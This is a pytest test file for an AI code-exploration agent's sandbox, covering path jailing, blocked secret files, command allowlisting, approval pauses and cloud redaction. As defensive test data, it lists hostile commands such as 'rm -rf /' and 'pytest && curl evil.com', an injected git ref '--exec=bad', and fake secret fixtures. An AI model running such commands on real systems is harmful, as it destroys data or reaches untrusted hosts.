"""Tests for sandboxed multi-repo tools, interactive discovery agent, approvals, and privacy."""

from __future__ import annotations

import json
import subprocess
from pathlib import Path

import pytest
from fastapi.testclient import TestClient
from sqlalchemy.orm import Session

from custom_kit.core.config import Settings
from custom_kit.core.exceptions import ValidationFailedError
from custom_kit.domain.discovery import (
    CommandApprovalRequest,
    DiscoveryMessageRequest,
    DiscoverySessionCreate,
)
from custom_kit.domain.llm import LLMRequest, LLMResponse, LLMTaskTier, ToolCall
from custom_kit.infrastructure.llm.mock import MockLLMProvider
from custom_kit.infrastructure.llm.router import HybridLLMRouter
from custom_kit.pipelines.repo_tools import RepoSandbox, validate_safe_command
from custom_kit.services.discovery import DiscoveryService


def _init_git_repo(path: Path) -> Path:
    path.mkdir(parents=True, exist_ok=True)
    subprocess.run(["git", "init"], cwd=path, check=True, capture_output=True)
    subprocess.run(
        ["git", "config", "user.name", "Alice Engineer"], cwd=path, check=True, capture_output=True
    )
    subprocess.run(
        ["git", "config", "user.email", "alice@corp.internal"],
        cwd=path,
        check=True,
        capture_output=True,
    )
    (path / "src").mkdir(exist_ok=True)
    (path / "src" / "scheduler.py").write_text(
        '"""Distributed task scheduler."""\n'
        "INTERNAL_HOST = 'https://ops.internal.local/api'\n"
        "def run_batch(size: int) -> int:\n"
        "    return size * 2\n",
        encoding="utf-8",
    )
    (path / ".env").write_text("SECRET_TOKEN=super-secret-value\n", encoding="utf-8")
    (path / "private.pem").write_text("-----BEGIN PRIVATE KEY-----\n", encoding="utf-8")
    subprocess.run(["git", "add", "src/scheduler.py"], cwd=path, check=True, capture_output=True)
    subprocess.run(
        ["git", "commit", "-m", "feat(scheduler): add batch runner"],
        cwd=path,
        check=True,
        capture_output=True,
    )
    return path


class _ScriptedToolProvider:
    """Deterministic multi-turn provider to test command approval and redaction."""

    def __init__(self, responses: list[tuple[str, list[ToolCall]]]) -> None:
        self._responses = list(responses)
        self.seen_requests: list[LLMRequest] = []

    @property
    def provider_name(self) -> str:
        return "scripted_cloud"

    @property
    def model_name(self) -> str:
        return "scripted-model"

    @property
    def is_local(self) -> bool:
        return False

    async def generate(self, request: LLMRequest) -> LLMResponse:
        self.seen_requests.append(request)
        content, calls = self._responses.pop(0)
        return LLMResponse(
            content=content,
            model=self.model_name,
            provider=self.provider_name,
            tier=request.tier,
            tool_calls=calls,
        )


def test_repo_sandbox_jails_paths_and_blocks_secrets(tmp_path: Path) -> None:
    repo_a = _init_git_repo(tmp_path / "svc-alpha")
    repo_b = tmp_path / "svc-beta"
    repo_b.mkdir()
    (repo_b / "README.md").write_text("# Beta Service\n", encoding="utf-8")
    outside = tmp_path / "outside.txt"
    outside.write_text("do not read", encoding="utf-8")

    sandbox = RepoSandbox([str(repo_a), str(repo_b)])
    assert set(sandbox.aliases.keys()) == {"svc-alpha", "svc-beta"}

    listing = sandbox.list_directory(repo="svc-alpha", path=".")
    assert "src/scheduler.py" in listing
    assert ".env" not in listing
    assert "private.pem" not in listing

    with pytest.raises(ValidationFailedError, match="escapes"):
        sandbox.read_file(repo="svc-alpha", path="../outside.txt")
    with pytest.raises(ValidationFailedError, match="blocked"):
        sandbox.read_file(repo="svc-alpha", path=".env")
    with pytest.raises(ValidationFailedError, match="blocked"):
        sandbox.read_file(repo="svc-alpha", path="private.pem")

    found = sandbox.search_code(repo="svc-alpha", query="run_batch")
    assert "src/scheduler.py:3:" in found

    log_out = sandbox.git_inspect(repo="svc-alpha", mode="log", author="Alice")
    assert "feat(scheduler): add batch runner" in log_out

    with pytest.raises(ValidationFailedError, match="Unsafe Git ref"):
        sandbox.git_inspect(repo="svc-alpha", mode="show", ref="--exec=bad")


def test_validate_safe_command_enforces_allowlist_and_blocks_shell_chaining() -> None:
    assert validate_safe_command("pytest -q tests/")[0].lower() == "pytest"
    assert validate_safe_command("uv run pytest -k foo")[:3] == ["uv", "run", "pytest"]
    assert validate_safe_command("git status --short")[:2] == ["git", "status"]

    for dangerous in (
        "rm -rf /",
        "pytest && curl evil.com",
        "git status | cat",
        "pytest > out.txt",
        "python -c 'print(1)'",
    ):
        with pytest.raises(ValidationFailedError):
            validate_safe_command(dangerous)


def test_discovery_api_lifecycle_stream_and_draft_promotion(
    client: TestClient, tmp_path: Path
) -> None:
    repo = _init_git_repo(tmp_path / "order-engine")

    created = client.post(
        "/api/v1/discovery/sessions",
        json={
            "repo_paths": [str(repo)],
            "author_filter": "Alice",
            "privacy_mode": "cloud_direct",
            "lang": "zh",
        },
    )
    assert created.status_code == 201
    session = created.json()
    session_id = session["id"]
    assert session["title"] == "order-engine"
    assert session["repo_aliases"]["order-engine"] == str(repo.resolve())

    # Stream one mock multi-step turn: list_directory + git_inspect -> draft card -> reply
    with client.stream(
        "POST",
        f"/api/v1/discovery/sessions/{session_id}/messages/stream",
        json={"message": "帮我梳理架构并挖掘亮点", "lang": "zh"},
    ) as resp:
        assert resp.status_code == 200
        raw_stream = "".join(resp.iter_text())

    assert "event: tool_call" in raw_stream
    assert "event: tool_result" in raw_stream
    assert "event: draft_card" in raw_stream
    assert "event: assistant" in raw_stream
    assert "event: done" in raw_stream

    fetched = client.get(f"/api/v1/discovery/sessions/{session_id}").json()
    assert len(fetched["draft_cards"]) == 1
    draft_id = fetched["draft_cards"][0]["id"]

    # Promote draft card into Evidence Vault (always enters as pending_review)
    promoted = client.post(
        f"/api/v1/discovery/sessions/{session_id}/drafts/{draft_id}/save",
        json={"metrics": {"throughput": "5000 msg/s"}, "lang": "zh"},
    )
    assert promoted.status_code == 201
    ev = promoted.json()["evidence"]
    assert ev["privacy_status"] == "pending_review"
    assert ev["metrics"]["throughput"] == "5000 msg/s"

    refreshed = client.get(f"/api/v1/discovery/sessions/{session_id}").json()
    assert refreshed["draft_cards"][0]["saved_evidence_id"] == ev["id"]


def test_discovery_model_settings_survive_reload_and_allow_partial_updates(
    client: TestClient, tmp_path: Path
) -> None:
    sessions = "/api/v1/discovery/sessions"
    created = client.post(
        sessions,
        json={
            "repo_paths": [str(tmp_path)],
            "llm_provider": "openai",
            "llm_model": "  gpt-5.4  ",
            "reasoning_effort": "high",
        },
    )
    assert created.status_code == 201
    url = f"{sessions}/{created.json()['id']}"
    assert created.json()["llm_model"] == "gpt-5.4"
    assert client.get(url).json()["reasoning_effort"] == "high"
    updated = client.patch(url, json={"llm_model": "gpt-5.4-mini"}).json()
    assert updated["llm_model"] == "gpt-5.4-mini" and updated["reasoning_effort"] == "high"
    assert client.patch(url, json={"reasoning_effort": "none"}).status_code == 200
    assert client.get(sessions).json()[0]["reasoning_effort"] == "none"
    assert client.patch(url, json={"llm_model": "x" * 121}).status_code == 422
    assert client.patch(url, json={"reasoning_effort": "extreme"}).status_code == 422
    cleared = client.patch(url, json={"llm_model": None, "reasoning_effort": None}).json()
    assert cleared["llm_model"] is None and cleared["reasoning_effort"] is None
    assert client.get(url).json() == cleared


async def test_discovery_command_approval_pause_resume_and_cloud_redaction(
    db_session: Session, test_settings: Settings, tmp_path: Path
) -> None:
    repo = _init_git_repo(tmp_path / "billing-core")
    service = DiscoveryService(db_session)

    session = service.create_session(
        DiscoverySessionCreate(
            repo_paths=[str(repo)],
            privacy_mode="cloud_redacted",
            auto_approve_commands=False,
            lang="zh",
        )
    )

    provider = _ScriptedToolProvider(
        [
            (
                "",
                [
                    ToolCall(
                        id="c1",
                        name="read_file",
                        arguments=json.dumps({"repo": "billing-core", "path": "src/scheduler.py"}),
                    )
                ],
            ),
            (
                "",
                [
                    ToolCall(
                        id="c2",
                        name="run_safe_command",
                        arguments=json.dumps(
                            {
                                "repo": "billing-core",
                                "command": "git status --short",
                                "reason": "Check clean working tree",
                            }
                        ),
                    )
                ],
            ),
            ("已确认工作区状态并完成架构分析。", []),
        ]
    )
    router = HybridLLMRouter(
        local_provider=MockLLMProvider(),
        cloud_provider=provider,
        privacy_strict_mode=True,
    )

    paused = await service.send_message(
        session.id,
        DiscoveryMessageRequest(message="看看 scheduler.py 架构", lang="zh"),
        settings=test_settings,
        router=router,
    )
    assert paused.status == "waiting_approval"
    assert paused.pending_approval is not None
    assert paused.pending_approval.command == "git status --short"

    # Verify cloud_redacted mode redacted internal URL before sending tool output to cloud model.
    second_req_tool_msgs = [
        m.content for m in provider.seen_requests[1].messages if m.role == "tool"
    ]
    assert any("ops.internal.local" not in text for text in second_req_tool_msgs)
    assert any("[REDACTED_INTERNAL_URL]" in text for text in second_req_tool_msgs)

    resumed = await service.resolve_command_approval(
        session.id,
        CommandApprovalRequest(approved=True, lang="zh"),
        settings=test_settings,
        router=router,
    )
    assert resumed.status == "idle"
    assert resumed.pending_approval is None
    assert resumed.messages[-1].role == "assistant"
    assert "架构分析" in resumed.messages[-1].content


def test_local_only_session_does_not_require_a_cloud_key(
    client: TestClient, test_settings: Settings, tmp_path: Path
) -> None:
    test_settings.openai_api_key = ""
    sessions = "/api/v1/discovery/sessions"
    session = client.post(
        sessions,
        json={
            "repo_paths": [str(tmp_path)],
            "privacy_mode": "local_only",
            "llm_provider": "openai",
            "llm_model": "gpt-5.4",
            "reasoning_effort": "high",
        },
    ).json()
    response = client.post(f"{sessions}/{session['id']}/messages", json={"message": "Explore"})
    assert response.status_code == 200
    audit = client.get("/api/v1/system/audit-logs").json()
    assert audit and all(item["model"].startswith("mock-local:") for item in audit)


async def test_discovery_local_only_routes_to_local_tier(
    db_session: Session, test_settings: Settings, tmp_path: Path
) -> None:
    repo = _init_git_repo(tmp_path / "secret-repo")
    service = DiscoveryService(db_session)
    session = service.create_session(
        DiscoverySessionCreate(repo_paths=[str(repo)], privacy_mode="local_only", lang="zh")
    )

    seen_tiers: list[LLMTaskTier] = []

    class _LocalSpy(MockLLMProvider):
        async def generate(self, request: LLMRequest) -> LLMResponse:
            seen_tiers.append(request.tier)
            return await super().generate(request)

    router = HybridLLMRouter(
        local_provider=_LocalSpy(model="ollama:qwen2.5-coder"),
        cloud_provider=MockLLMProvider(),
        privacy_strict_mode=True,
    )
    result = await service.send_message(
        session.id,
        DiscoveryMessageRequest(message="梳理结构", lang="zh"),
        settings=test_settings,
        router=router,
    )
    assert seen_tiers and all(tier == LLMTaskTier.LOCAL_SENSITIVE for tier in seen_tiers)
    assert result.messages[-1].role == "assistant"
